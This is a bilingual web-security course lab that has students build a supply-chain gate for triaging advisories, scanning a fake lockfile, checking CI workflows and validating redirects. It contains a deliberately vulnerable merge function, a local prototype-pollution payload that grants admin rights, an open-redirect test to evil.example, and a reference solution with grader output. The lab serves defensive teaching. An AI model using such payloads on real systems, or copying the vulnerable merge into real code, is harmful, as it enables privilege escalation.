<span class="tok-comment"># Install exactly what the lockfile says, running no scripts. It fails if package.json and lockfile disagree.</span>
npm ci --ignore-scripts

<span class="tok-comment"># Which install scripts are not approved yet? Only lists them, approves nothing.</span>
npm approve-scripts --allow-scripts-pending</code></pre>
<div class="callout warn"><p><strong><code>--ignore-scripts</code> turns off more than strangers' scripts.</strong> It also skips the scripts of packages you approved (such as <code>sharp</code> in this lab) and your own project's <code>postinstall</code>/<code>prepare</code>, so CI or the app may break with a confusing error (native binary or generated client missing). After <code>npm ci --ignore-scripts</code>, run the needed steps explicitly, e.g. <code>npm rebuild approved-package --ignore-scripts=false</code>, <code>npx prisma generate</code> (if you use Prisma) or <code>npm run your-setup-script</code>, then run the tests to confirm.</p></div>
<p><strong>Install script behaviour depends on your npm version</strong> (check <code>npm -v</code>). From npm 11.16.0, npm lists packages whose scripts are not reviewed but on the 11 line still runs them. npm 12 by default does <strong>not</strong> run dependency install scripts unless allowed in the <code>allowScripts</code> field of <code>package.json</code>. So Lesson 8.2's "npm install runs postinstall by itself" holds for npm 11 and earlier, or when the package has been allowed. On older versions set <code>ignore-scripts=true</code> in <code>.npmrc</code>.</p>
<p>Other tools people use: OSV-Scanner, Trivy, Snyk (known vulnerabilities), Dependabot/Renovate (update PRs), Socket (package behaviour). None of them replaces reading the result and deciding.</p>

<h3>9. Marking rubric (total 10)</h3>
<table><thead><tr><th>Criterion</th><th>Evidence</th><th>Points</th></tr></thead><tbody>
<tr><td>Attack blocked, feature kept</td><td>C1 PASS</td><td>2</td></tr>
<tr><td>Triage and dependency path</td><td>C2 PASS</td><td>2</td></tr>
<tr><td>Lockfile scan</td><td>C3 PASS</td><td>1.5</td></tr>
<tr><td>Workflow check</td><td>C4 PASS</td><td>1</td></tr>
<tr><td>Complete inventory</td><td>C5 PASS</td><td>1</td></tr>
<tr><td>Safe redirect</td><td>C6 PASS</td><td>1</td></tr>
<tr><td>No false alarm on a clean project</td><td>C7 PASS</td><td>0.5</td></tr>
<tr><td>Half-page report</td><td>Self-marked: all 3 points of requirement 7</td><td>1</td></tr>
</tbody></table>
<p>8 points or more passes. The grader gives up to 9, the report 1.</p>

<h3>How companies do it</h3>
<ul>
<li>Any PR touching <code>package.json</code> or the lockfile is reviewed: what is the new package for, what does it drag in, does it have scripts.</li>
<li>CI is the gate: install with <code>npm ci</code>, test, then scan dependencies; red means no merge.</li>
<li>An unpatched advisory needs an owner, a deadline and a written reason (never "mute it").</li>
<li>Every release keeps its SBOM, so a new vulnerability can be traced to services in minutes.</li>
</ul>
<p>A real student project once leaked a third-party API key because the client called that service directly with a <code>NEXT_PUBLIC_*</code> variable baked in at build time; the fix was to go through the backend. The lesson for this lab: whatever ends up in your build must be <em>checked</em>, not assumed.</p>

<h3>And in Spring Boot?</h3>
<p>Same four questions, different tools. <code>mvn dependency:tree</code> answers "who pulls this in"; Spring Boot manages versions for you, and to force a patched one you override the matching <strong>property</strong> in <code>pom.xml</code>. This is not run here; the version number is illustrative, look up the current fix and never override below the version Boot already manages.</p>
<pre><code class="language-html">&lt;properties&gt;
  &lt;log4j2.version&gt;2.24.3&lt;/log4j2.version&gt;
&lt;/properties&gt;</code></pre>
<pre><code class="language-bash">mvn dependency:tree
mvn dependency:analyze
mvn org.cyclonedx:cyclonedx-maven-plugin:makeAggregateBom</code></pre>
<p>OWASP Dependency-Check can look for known vulnerabilities. Maven has no npm-style <code>postinstall</code>, but build plugins are still code running on your machine and CI, so choose them carefully.</p>

<h3>Interviewers will ask</h3>
<ul>
<li><strong>"npm audit reports a critical. What first?"</strong> — Find who pulls it in, whether it is production or dev, whether our code reaches it; then take the smallest fix, test, deploy.</li>
<li><strong>"What does a lockfile protect and not protect?"</strong> — It keeps exact versions and detects swapped files via integrity; it does not know whether the pinned version is malicious or vulnerable.</li>
<li><strong>"What is dependency confusion?"</strong> (advanced variant) — An attacker publishes a public package with your internal package's name so the build fetches the wrong one. Defence: use a scope (an <code>@company/</code> prefix) bound to the internal registry.</li>
</ul>

<h3>🚀 Extra challenges</h3>
<ul>
<li>Make <code>chainTo</code> handle nested copies with several versions (the reference solution follows top-level packages only).</li>
<li>Export <code>listComponents</code> as a JSON file with <code>bomFormat: "CycloneDX"</code>, then compare it with the CycloneDX specification.</li>
<li>Add a <code>LOOKALIKE</code> rule for two swapped letters (e.g. <code>exrpess</code>), with a case that must not alarm.</li>
<li>Write cases showing what your <code>checkWorkflow</code> misses: <code>docker://…</code>, reusable workflows, job-level <code>permissions</code> only. A line-based check does not replace a real YAML parser.</li>
</ul>

<h3>🛠 Project Milestone 8: your project gets a supply chain gate</h3>
<p>Apply it to the topic you registered in <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here</a>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">In the repo</span><span class="lz-v">Committed lockfile; .npmrc; approved-script policy; direct dependencies with reasons.</span></div>
<div class="lz-layer"><span class="lz-k">In CI</span><span class="lz-v">npm ci, tests, production audit; actions pinned by SHA; minimal permissions.</span></div>
<div class="lz-layer"><span class="lz-k">On a schedule</span><span class="lz-v">Dependabot or Renovate opens PRs; a person reads them.</span></div>
<div class="lz-layer"><span class="lz-k">In an incident</span><span class="lz-v">The SBOM of the running build, searchable in minutes.</span></div>
</div>
<table><thead><tr><th>Topic</th><th>Packages to inspect most (suggestion)</th><th>Test that must stay green after upgrades</th></tr></thead><tbody>
<tr><td><strong>LabFlow (lab room booking API)</strong></td><td>Authentication, JSON input handling</td><td>A student cannot read an admin route</td></tr>
<tr><td><strong>Mini course shop</strong></td><td>Payment SDK, Markdown renderer</td><td>A webhook with a bad signature is refused</td></tr>
<tr><td><strong>Points wallet / test payments</strong></td><td>Token library, ORM</td><td>No transfer beyond the balance</td></tr>
<tr><td><strong>Mini social network</strong></td><td>HTML sanitiser, image processing</td><td>A post with a script cannot run</td></tr>
<tr><td><strong>Submission portal</strong></td><td>File upload, unzip</td><td>A wrong file type is refused</td></tr>
<tr><td><strong>Your own topic</strong></td><td>Packages touching user data or secrets</td><td>Your most important permission rule</td></tr>
</tbody></table>
<p><strong>Submit:</strong> repo link + commit; <code>docs/supply-chain.md</code> (triaged audit result, packages removed or kept and why); the CI workflow; the SBOM file. No <code>.env</code> or keys.</p>
<p><strong>Note for CI:</strong> if you use <code>npm ci --ignore-scripts</code>, the approved-script policy does not run by itself. Add explicit steps for the approved packages and your own setup (<code>npm rebuild approved-package --ignore-scripts=false</code>, <code>npx prisma generate</code>, …) before the tests (see section 8).</p>
<p><strong>Done when:</strong> CI is green with <code>npm ci</code>; every external <code>uses:</code> is pinned by SHA; every remaining production advisory has an action, deadline and reason; the test in the last column is still green.</p>

<h3>✅ Reference solution (read only after you finish)</h3>
<p><code>?.</code> (optional chaining) returns <code>undefined</code> instead of crashing when the left side is missing: <code>({}).a?.b</code> is <code>undefined</code>. <code>url.pathname + url.search + url.hash</code> rebuilds the normalised path without the host.</p>
<p><code>gate-solution.mjs</code></p>
<pre><code class="language-javascript">export const overrides = { 'mini-merge': '1.2.1' };

// Shortest chain from the project to the package: who pulled it in?
function chainTo(lock, wanted) {
  const root = lock.packages[''];
  const queue = Object.keys({ ...root.dependencies, ...root.devDependencies }).map((n) =&gt; [n]);
  const seen = new Set();
  while (queue.length) {
    const chain = queue.shift();
    const name = chain.at(-1);
    if (name === wanted) return chain;
    if (seen.has(name)) continue;
    seen.add(name);
    const deps = lock.packages['node_modules/' + name]?.dependencies ?? {};
    for (const dep of Object.keys(deps)) queue.push([...chain, dep]);
  }
  return [];
}

export function triage(advisories, lock, reachable) {
  return advisories.map((a) =&gt; {
    const dev = lock.packages['node_modules/' + a.name]?.dev === true;
    const serious = a.severity === 'critical' || a.severity === 'high';
    let action = 'fix-soon';
    if (dev) action = 'schedule';
    else if (serious &amp;&amp; reachable[a.name] !== false) action = 'fix-now'; // unknown = reachable
    return { id: a.id, path: chainTo(lock, a.name), action };
  });
}

const entries = (lock) =&gt; Object.entries(lock.packages)
  .filter(([path]) =&gt; path !== '')
  .map(([path, info]) =&gt; ({ name: path.split('node_modules/').at(-1), ...info }));

// True when a and b differ by exactly one inserted, removed or replaced letter.
function oneEditApart(a, b) {
  if (a === b || Math.abs(a.length - b.length) &gt; 1) return false;
  let i = 0;
  while (i &lt; a.length &amp;&amp; a[i] === b[i]) i++;
  const skipA = a.length &gt;= b.length ? 1 : 0;
  const skipB = b.length &gt;= a.length ? 1 : 0;
  return a.slice(i + skipA) === b.slice(i + skipB);
}

export function scanLock(lock, policy) {
  const found = [];
  for (const p of entries(lock)) {
    if (p.hasInstallScript &amp;&amp; !policy.allowedScripts.includes(p.name + '@' + p.version)) found.push('SCRIPT:' + p.name);
    if (!p.resolved?.startsWith('https://registry.npmjs.org/')) found.push('SOURCE:' + p.name);
    if (!p.integrity) found.push('NO_INTEGRITY:' + p.name);
    if (!policy.popular.includes(p.name) &amp;&amp; policy.popular.some((x) =&gt; oneEditApart(p.name, x))) found.push('LOOKALIKE:' + p.name);
  }
  return found.sort();
}

export function checkWorkflow(text) {
  const found = [];
  const code = text.split('&#92;n').map((line) =&gt; line.replace(/&#92;s*#.*$/, ''));
  for (const line of code) {
    const uses = line.match(/uses:&#92;s*(&#92;S+)/)?.[1];
    if (uses &amp;&amp; !uses.startsWith('./') &amp;&amp; !/@[0-9a-f]{40}$/.test(uses)) found.push('UNPINNED:' + uses);
    if (/&#92;bnpm (install|i)&#92;b/.test(line)) found.push('NPM_INSTALL');
    if (/&#92;bnpm ci&#92;b/.test(line) &amp;&amp; !line.includes('--ignore-scripts')) found.push('SCRIPTS_ON');
  }
  if (!code.some((line) =&gt; line.startsWith('permissions:'))) found.push('NO_PERMISSIONS');
  return found.sort();
}

export function listComponents(lock) {
  return entries(lock).map((p) =&gt; 'pkg:npm/' + p.name.replace('@', '%40') + '@' + p.version).sort();
}

export function safeNext(next, origin) {
  if (!next.startsWith('/')) return null;
  try {
    const url = new URL(next, origin);
    if (url.origin !== origin || url.pathname.startsWith('//')) return null;
    return url.pathname + url.search + url.hash;
  } catch {
    return null;
  }
}</code></pre>
<p><code>node 01-attack.mjs ./gate-solution.mjs</code></p>
<div class="out">GET  /api/admin/stats (before)     403 FORBIDDEN
POST /api/preferences (payload)    200 {"theme":"light"}
GET  /api/admin/stats (after)      403 FORBIDDEN
GET  /login?next=//evil.example    400 BAD_NEXT
lock scan findings: 4</div>
<p><code>node 02-grade.mjs ./gate-solution.mjs</code></p>
<div class="out">PASS C1 attack blocked, feature still works +2
PASS C2 triage: action and dependency path +2
PASS C3 lockfile scan finds the planted package +1.5
PASS C4 workflow weaknesses +1
PASS C5 component list is complete +1
PASS C6 redirect stays on our site +1
PASS C7 a clean project raises nothing +0.5
SCORE 9/9 (+1 point for your written report)</div>
<p>Limits of this solution: it matches text lines and fake data, good for learning the rules, not a production tool. In a real project, try an in-range update first (<code>npm update</code>, or <code>npm audit fix</code> without <code>--force</code>); use an override only when the parent's range blocks the fix. After adding one, run <code>npm install</code> so the lockfile changes, verify with <code>npm ls</code>, and remove the override once the parent package uses the fix itself.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>01-attack.mjs</code> with the starter and explain why the third line shows 200.</li>
<li>Copy <code>gate-starter.mjs</code> to <code>gate.mjs</code>; do <code>overrides</code> first and run <code>node 02-grade.mjs ./gate.mjs</code> until C1 passes.</li>
<li>Continue with C2 → C6, one function at a time, grading after each.</li>
<li>In <code>fixtures.mjs</code> set <code>reachable['mini-config-loader']</code> to <code>true</code> and predict what <code>triage</code> changes (restore it afterwards).</li>
</ol><p><strong>Done when:</strong> the grader prints <code>SCORE 9/9</code> for your <code>gate.mjs</code>.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Supply chain</span><span class="v">All code, tools and services from others that enter your product.</span></div>
<div class="kv"><span class="k">Transitive dependency</span><span class="v">A package installed because another package needs it.</span></div>
<div class="kv"><span class="k">Overrides</span><span class="v">A package.json field forcing a version for a deep dependency.</span></div>
<div class="kv"><span class="k">Triage</span><span class="v">Deciding which advisory to handle first by real risk.</span></div>
<div class="kv"><span class="k">Reachability</span><span class="v">Whether outside data can get to the flawed code.</span></div>
<div class="kv"><span class="k">Install script</span><span class="v">Package code that wants to run during installation.</span></div>
<div class="kv"><span class="k">SBOM</span><span class="v">The list of all components of a software build.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Patching a dependency means choosing the right version and proving it with tests, not clearing the red text.</li>
<li>Advisory severity must be combined with: production or dev, and can our code reach it.</li>
<li>A fresh malicious package often has no advisory, so inspect scripts, sources, hashes and names.</li>
<li>CI holds secrets: pin actions by SHA, grant the minimum, install with <code>npm ci</code>.</li>
<li>Only a full inventory, transitive included, tells you whether a new flaw affects you.</li>
<li>Each dependency removed is one worry less, as long as the replacement is tested against bypasses.</li>
</ul>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">See A03 Software Supply Chain Failures.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">What to do with and without an available fix.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/NPM_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP NPM Security Cheat Sheet</span><span class="lc-sub">A checklist for safer package installs.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/v11/commands/npm-approve-scripts" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">npm docs — npm approve-scripts</span><span class="lc-sub">How to approve install scripts per package.</span></span>
</a>
<a class="link-card" href="https://github.blog/changelog/2026-06-09-upcoming-breaking-changes-for-npm-v12/" target="_blank" rel="noopener">
  <span class="lc-ico">📰</span>
  <span class="lc-body"><span class="lc-title">GitHub Changelog — npm v12 breaking changes</span><span class="lc-sub">Why install scripts are blocked by default.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 8 · Lab 8.5 · Chuỗi cung ứng &amp; thư viện phụ thuộc</span>
<h2>Dựng một cổng gác chặn thư viện nguy hiểm trước khi nó lên máy chủ</h2>
<p class="lead">Bốn bài trước cho bạn từng mảnh: đọc cảnh báo, chặn gói độc, tự động cập nhật, bớt phụ thuộc. Lab này ghép chúng thành một chương trình <strong>gate</strong> (cổng gác: đạt thì cho qua, không đạt thì chặn) mà bạn tự viết, có máy chấm, rồi áp vào dự án của chính bạn.</p>

<h3>1. Bối cảnh và đề bài</h3>
<p>Tối thứ Sáu, nhóm đồ án của bạn chuẩn bị deploy một web đặt phòng lab. Trưởng nhóm nhắn: "npm audit thấy đỏ, mình định chạy <code>npm audit fix --force</code> cho xanh rồi đẩy lên nhé?". Trong dự án lúc này có:</p>
<ul>
<li>Một <strong>transitive dependency</strong> (phụ thuộc bắc cầu: gói do gói khác kéo vào) dính lỗi <strong>prototype pollution</strong> (ô nhiễm nguyên mẫu: dữ liệu ngoài sửa được "khuôn chung" của mọi object).</li>
<li>Một gói tên rất giống <code>express</code> mà không ai nhớ đã thêm lúc nào. Đây là kiểu <strong>typosquatting</strong> (đăng gói giả tên để đón người gõ nhầm).</li>
<li>Một <strong>workflow</strong> (tệp mô tả việc CI tự chạy) dùng action của người lạ theo nhánh <code>@main</code>.</li>
<li>Một gói tí hon kiểm địa chỉ chuyển hướng, đã bị bỏ hoang và kiểm sai.</li>
</ul>
<p><strong>Liên tưởng:</strong> bạn là bảo vệ ở cổng bếp một quán ăn. Trước khi nguyên liệu vào bếp, bạn kiểm: nhà cung cấp có đúng tên không, tem niêm phong còn không, có ai đòi vào thẳng bếp không, lô nào đang bị thu hồi, và trong kho đang có những gì.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Vá đúng chỗ (Bài 8.1)</div><div class="lz-nsub">Thử cập nhật trong dải trước; gói cha chặn bản vá thì mới ép bằng overrides. Phân loại cảnh báo theo mức độ thật.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Soi lockfile (Bài 8.2)</div><div class="lz-nsub">Script cài đặt lạ, nguồn tải lạ, thiếu mã băm, tên nhái.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Soi CI và kiểm kê (Bài 8.3)</div><div class="lz-nsub">Action ghim bằng SHA, quyền tối thiểu, danh sách thành phần.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Bỏ gói thừa (Bài 8.4)</div><div class="lz-nsub">Thay gói bỏ hoang bằng API có sẵn, và có test cho các kiểu lách.</div></div></div>
</div>
<div class="callout danger"><p><strong>Luật đạo đức:</strong> mọi đòn tấn công trong lab chỉ chạy vào server thử do chính bạn bật ở <code>127.0.0.1</code>. Không gửi payload (dữ liệu tấn công) vào web của người khác, không đăng gói giả tên lên npm. Làm vậy khi chưa được phép là vi phạm pháp luật.</p></div>
<p><strong>Kẻ xấu ngoài đời đã làm gì?</strong></p>
<ul>
<li><strong>Equifax 2017</strong> (CVE-2017-5638, Apache Struts): bản vá đã có từ tháng 3/2017 nhưng một cổng web chưa được vá; dữ liệu của khoảng 147 triệu người bị lộ. Phòng: kiểm kê và vá theo mức độ ưu tiên.</li>
<li><strong>event-stream 2018</strong> (npm): người bảo trì mới thêm một phụ thuộc chứa mã đánh cắp ví Bitcoin. Phòng: đọc thay đổi của lockfile trong mọi PR (pull request: yêu cầu gộp mã).</li>
<li><strong>tj-actions/changed-files 03/2025</strong> (CVE-2025-30066): tag bị dời sang commit độc, bí mật có thể bị in ra log CI. Phòng: ghim action bằng commit SHA.</li>
</ul>

<h3>2. Chuẩn bị</h3>
<p>Cần Node 22 trở lên, không cài gói nào, không cần mạng. Tạo một thư mục trống rồi chép các tệp ở mục 3 và mục 5 vào đó (tệp ở mục 7 để sau, xem bảng). <strong>Toàn bộ gói, phiên bản và cảnh báo trong lab là dữ liệu giả</strong> (mã <code>LAB-ADV-*</code> không phải CVE thật; tên <code>sharp</code> chỉ mượn để có một gói được phép chạy script). Không tải, không cài gì thật.</p>
<table><thead><tr><th>Tệp</th><th>Vai trò</th><th>Bạn có sửa không?</th></tr></thead><tbody>
<tr><td><code>fixtures.mjs</code></td><td>Lockfile giả, cảnh báo giả, chính sách, workflow</td><td>Không</td></tr>
<tr><td><code>app.mjs</code></td><td>Web thử trên 127.0.0.1</td><td>Không</td></tr>
<tr><td><code>gate-starter.mjs</code></td><td>Mã khởi đầu</td><td><strong>Có</strong> — chép thành <code>gate.mjs</code> rồi sửa</td></tr>
<tr><td><code>01-attack.mjs</code></td><td>Cho thấy lỗ hổng bằng mắt</td><td>Không</td></tr>
<tr><td><code>02-grade.mjs</code></td><td>Máy chấm</td><td>Không</td></tr>
<tr><td><code>03-half-fix.mjs</code></td><td>Mục 7: cho thấy các cách vá chưa đủ. Nó import <code>gate-solution.mjs</code></td><td>Không — chỉ chạy sau khi đã chép lời giải ở cuối bài</td></tr>
</tbody></table>

<h3>3. Mã khởi đầu (chạy được, nhưng ngây thơ)</h3>
<p><strong>lockfile</strong> (tệp khoá <code>package-lock.json</code>) ghi chính xác mọi gói đã cài. Trong <code>fixtures.mjs</code>, mỗi khoá <code>node_modules/…</code> là một gói; <code>dev: true</code> nghĩa là chỉ dùng lúc phát triển; <code>hasInstallScript</code> nghĩa là gói đòi chạy mã khi cài; <code>integrity</code> là mã băm để phát hiện tệp bị tráo.</p>
<p>Cú pháp cần biết: <code>...extra</code> (spread — trải thuộc tính) chép mọi thuộc tính của <code>extra</code> vào object mới. Ví dụ <code>{ a: 1, ...{ b: 2 } }</code> cho ra <code>{ a: 1, b: 2 }</code>.</p>
<p><code>fixtures.mjs</code></p>
<pre><code class="language-javascript">// Chỉ là dữ liệu giả: không tải, không cài gì.
const REG = 'https://registry.npmjs.org/';
const pkg = (name, version, extra = {}) =&gt; ({
  version, resolved: REG + name + '/-/' + version + '.tgz', integrity: 'sha512-DEMO', ...extra,
});

export const lock = {
  lockfileVersion: 3,
  packages: {
    '': {
      dependencies: { 'mini-config-loader': '^3.0.0', 'tiny-redirect-guard': '0.1.0', sharp: '0.33.0', expresss: '^1.0.0' },
      devDependencies: { 'mini-lint': '^2.0.0' },
    },
    // Ghim cứng (không có ^): cập nhật trong dải không bao giờ lên được bản vá 1.2.1.
    'node_modules/mini-config-loader': pkg('mini-config-loader', '3.0.0', { dependencies: { 'mini-merge': '1.2.0' } }),
    'node_modules/mini-merge': pkg('mini-merge', '1.2.0'),
    'node_modules/tiny-redirect-guard': pkg('tiny-redirect-guard', '0.1.0'),
    'node_modules/sharp': pkg('sharp', '0.33.0', { hasInstallScript: true }),
    'node_modules/expresss': { version: '1.0.0', resolved: 'http://files.lab.invalid/expresss.tgz', hasInstallScript: true },
    'node_modules/mini-lint': pkg('mini-lint', '2.0.0', { dev: true, dependencies: { 'mini-glob': '^1.0.0', '@lab/colors': '1.0.0' } }),
    'node_modules/mini-glob': pkg('mini-glob', '1.0.0', { dev: true }),
    'node_modules/mini-lint/node_modules/@lab/colors': pkg('@lab/colors', '1.0.0', { dev: true }),
  },
};

// Cảnh báo tự bịa (LAB-ADV-*), không phải CVE hay GHSA thật.
export const advisories = [
  { id: 'LAB-ADV-1', name: 'mini-merge', severity: 'critical', fixed: '1.2.1' },
  { id: 'LAB-ADV-2', name: 'mini-glob', severity: 'high', fixed: '1.0.1' },
  { id: 'LAB-ADV-3', name: 'mini-config-loader', severity: 'high', fixed: '3.0.1' },
];

// Điều bạn biết sau khi đọc mã: dữ liệu ngoài có tới được hàm lỗi không?
export const reachable = { 'mini-merge': true, 'mini-glob': false, 'mini-config-loader': false };

export const policy = { allowedScripts: ['sharp@0.33.0'], popular: ['express', 'sharp', 'react', 'lodash'] };

export const workflow = &#96;name: ci
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: some-vendor/changed-files@main
      - run: npm install
      - run: npm test
&#96;;</code></pre>
<p>Web thử có ba đường: lưu tuỳ chọn giao diện, xem số liệu quản trị, và đăng nhập rồi chuyển hướng theo <code>?next=</code>. Biến <code>registry</code> giả lập "cài đặt": <code>overrides</code> bạn khai quyết định app nhận bản <code>mini-merge</code> nào. Đây là mô phỏng, không phải npm thật.</p>
<p><code>app.mjs</code></p>
<pre><code class="language-javascript">import http from 'node:http';

// Hai "bản đã phát hành" của gói bắc cầu, thêm một bản lớn phá vỡ.
function mergeOld(target, source) {
  for (const key of Object.keys(source)) {
    if (source[key] &amp;&amp; typeof source[key] === 'object') {
      if (!target[key]) target[key] = {};
      mergeOld(target[key], source[key]);
    } else target[key] = source[key];
  }
  return target;
}
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);
function mergeFixed(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue;
    if (source[key] &amp;&amp; typeof source[key] === 'object') {
      if (!Object.hasOwn(target, key)) target[key] = {};
      mergeFixed(target[key], source[key]);
    } else target[key] = source[key];
  }
  return target;
}
const registry = {
  '1.2.0': { merge: mergeOld },
  '1.2.1': { merge: mergeFixed },
  '2.0.0': { deepMerge: mergeFixed }, // đổi tên hàm xuất ra: thay đổi phá vỡ
};

// Mô phỏng "cài đặt": override của bạn quyết định app nhận bản nào.
export function startApp(impl, port) {
  const version = impl.overrides['mini-merge'] ?? '1.2.0';
  const lib = registry[version];
  const origin = 'http://127.0.0.1:' + port;
  const server = http.createServer(async (req, res) =&gt; {
    const send = (status, body, headers = {}) =&gt; { res.writeHead(status, headers); res.end(body); };
    try {
      const url = new URL(req.url, origin);
      if (url.pathname === '/api/preferences') {
        let raw = '';
        for await (const chunk of req) raw += chunk;
        return send(200, JSON.stringify(lib.merge({ theme: 'light' }, JSON.parse(raw))));
      }
      if (url.pathname === '/api/admin/stats') {
        const user = { name: 'student' };
        return user.isAdmin ? send(200, 'SECRET-STATS') : send(403, 'FORBIDDEN');
      }
      if (url.pathname === '/login') {
        const target = impl.safeNext(url.searchParams.get('next') ?? '/', origin);
        return target ? send(302, '', { Location: target }) : send(400, 'BAD_NEXT');
      }
      send(404, 'NOT_FOUND');
    } catch (err) { send(500, err.constructor.name); }
  });
  const call = async (path, body) =&gt; {
    const r = await fetch(origin + path, { method: body ? 'POST' : 'GET', body, redirect: 'manual' });
    return { status: r.status, body: await r.text(), location: r.headers.get('location') };
  };
  const close = () =&gt; { delete Object.prototype.isAdmin; server.closeAllConnections(); server.close(); };
  return new Promise((ok) =&gt; server.listen(port, '127.0.0.1', () =&gt; ok({ call, close, origin })));
}</code></pre>
<p>Hai cú pháp trong tệp trên: <code>a ?? b</code> lấy <code>b</code> khi <code>a</code> là <code>null</code>/<code>undefined</code>; <code>for await (const chunk of req)</code> đọc thân request từng mẩu cho tới hết.</p>
<p><code>gate-starter.mjs</code></p>
<pre><code class="language-javascript">// Mã khởi đầu: chạy được nhưng chỗ nào cũng ngây thơ. Sửa cả sáu export.
export const overrides = {}; // giống "overrides" trong package.json

export function triage(advisories, lock, reachable) {
  return advisories.map((a) =&gt; ({ id: a.id, path: [a.name], action: 'fix-now' }));
}

export function scanLock(lock, policy) {
  return []; // "npm audit sạch là ổn rồi"
}

export function checkWorkflow(text) {
  return text.includes('@main') ? ['UNPINNED:@main'] : [];
}

export function listComponents(lock) {
  return Object.keys(lock.packages[''].dependencies); // chỉ phụ thuộc trực tiếp
}

export function safeNext(next, origin) {
  return next.startsWith('/') ? next : null;
}</code></pre>
<p><code>01-attack.mjs</code></p>
<pre><code class="language-javascript">import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { startApp } from './app.mjs';
import { lock, policy } from './fixtures.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
const app = await startApp(impl, 18555); // chỉ 127.0.0.1: app của chính bạn
const show = (label, r) =&gt; console.log(label.padEnd(34), r.status, r.location ?? r.body);
try {
  show('GET  /api/admin/stats (before)', await app.call('/api/admin/stats'));
  show('POST /api/preferences (payload)', await app.call('/api/preferences', '{"__proto__":{"isAdmin":true}}'));
  show('GET  /api/admin/stats (after)', await app.call('/api/admin/stats'));
  show('GET  /login?next=//evil.example', await app.call('/login?next=%2F%2Fevil.example'));
  console.log('lock scan findings:', impl.scanLock(lock, policy).length);
} finally { app.close(); }</code></pre>
<p>Chạy: <code>node 01-attack.mjs ./gate-starter.mjs</code></p>
<div class="out">GET  /api/admin/stats (before)     403 FORBIDDEN
POST /api/preferences (payload)    200 {"theme":"light"}
GET  /api/admin/stats (after)      200 SECRET-STATS
GET  /login?next=//evil.example    302 //evil.example
lock scan findings: 0</div>
<p>Đọc kết quả: sinh viên thường bị 403, gửi một request đổi giao diện, rồi <strong>thành admin</strong>. Đường đăng nhập chịu chuyển người dùng sang <code>//evil.example</code> (trình duyệt hiểu đó là một trang khác — nền cho lừa đảo). Và bộ soi lockfile báo 0 vấn đề dù trong đó có gói giả tên.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Gửi JSON có __proto__</span><span class="lz-d">Trông như một request lưu tuỳ chọn bình thường.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Gói bắc cầu gộp đệ quy</span><span class="lz-d">Nó đi theo khoá __proto__ tới Object.prototype dùng chung.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Mọi object "thừa kế" isAdmin</span><span class="lz-d">Kể cả object user được tạo mới ở request sau.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Cửa quản trị mở</span><span class="lz-d">Mã route của bạn không sai một chữ, nhưng vẫn thủng.</span></div>
</div>

<h3>4. Yêu cầu (đánh số)</h3>
<ol>
<li><strong>overrides</strong> (trường ép phiên bản cho phụ thuộc bắc cầu): trong lab, <code>mini-config-loader</code> ghim cứng <code>mini-merge</code> ở <code>1.2.0</code>; hãy khai sao cho cả hai kiểu payload (<code>__proto__</code> và <code>constructor.prototype</code>) không còn tác dụng, mà request bình thường <code>{"theme":"dark"}</code> vẫn trả đúng.</li>
<li><strong>triage</strong> (phân loại cảnh báo): trả mảng <code>{ id, path, action }</code>. Luật: gói <code>dev</code> ⇒ <code>schedule</code> (lên lịch); gói production, mức <code>high</code>/<code>critical</code>, và mã của mình chạm tới được ⇒ <code>fix-now</code>; còn lại ⇒ <code>fix-soon</code>. <strong>Chưa biết có chạm tới không thì coi là có.</strong> <code>path</code> là chuỗi gói từ dự án tới gói lỗi.</li>
<li><strong>scanLock</strong>: trả mảng chuỗi <code>LUẬT:tên-gói</code>, đã sắp xếp. <code>SCRIPT</code>: có script cài đặt mà <code>tên@phiên-bản</code> chưa được duyệt. <code>SOURCE</code>: không tải từ <code>https://registry.npmjs.org/</code>. <code>NO_INTEGRITY</code>: thiếu mã băm. <code>LOOKALIKE</code>: tên lệch đúng một chữ so với gói phổ biến trong chính sách.</li>
